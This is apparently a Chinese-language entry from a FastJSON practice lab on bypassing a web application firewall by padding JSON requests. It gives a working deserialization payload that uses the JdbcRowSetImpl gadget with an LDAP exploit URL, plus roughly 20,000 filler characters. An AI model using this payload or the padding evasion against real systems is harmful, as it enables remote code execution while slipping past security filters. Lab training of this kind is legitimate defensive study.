---
id: waf-padding
title: 字符填充绕过
category: WAF 绕过技巧
navLabel: 字符填充
navOrder: 28
learnOrder: 52
difficulty: 入门
affected: 原始场景
scenario: waf-padding
businessEndpoint: /api/parse
businessField: prefs
summary: 和 SQL 注入一样，WAF 会放行数据包过大的请求。在 JSON 中添加大量填充字符。
source: 1.0.0
versions: all
---

# 字符填充绕过

## 概述
和 SQL 注入一样，WAF 会放行数据包过大的请求。在 JSON 中添加大量填充字符。

## 场景信息
- 适用：所有版本
- 方式：大数据包

## 复现步骤
1. 阅读上方原理与场景信息；
2. 在右侧业务场景或专家模式（/api/parse）发送下方 Payload；
3. 观察验证面板（业务响应 / 产物 / beacon / 命令输出）。

## Payload（原始场景）
```json
{
  "@type":"com.sun.rowset.JdbcRowSetImpl",
  "dataSourceName":"ldap://127.0.0.1:1389/Exploit",
  "autoCommit":true,
  "padding":"AAAA...（2万个填充字符）"
}
```

## 说明
本篇由 1.0.0 原项目场景「字符填充绕过」全量导入，保证知识条目完整；详细链级跟踪可在后续版本继续深化。

## 来源
- FastJSON 靶场 1.0.0 场景：`waf-padding`
- 默认端点：`/api/parse`
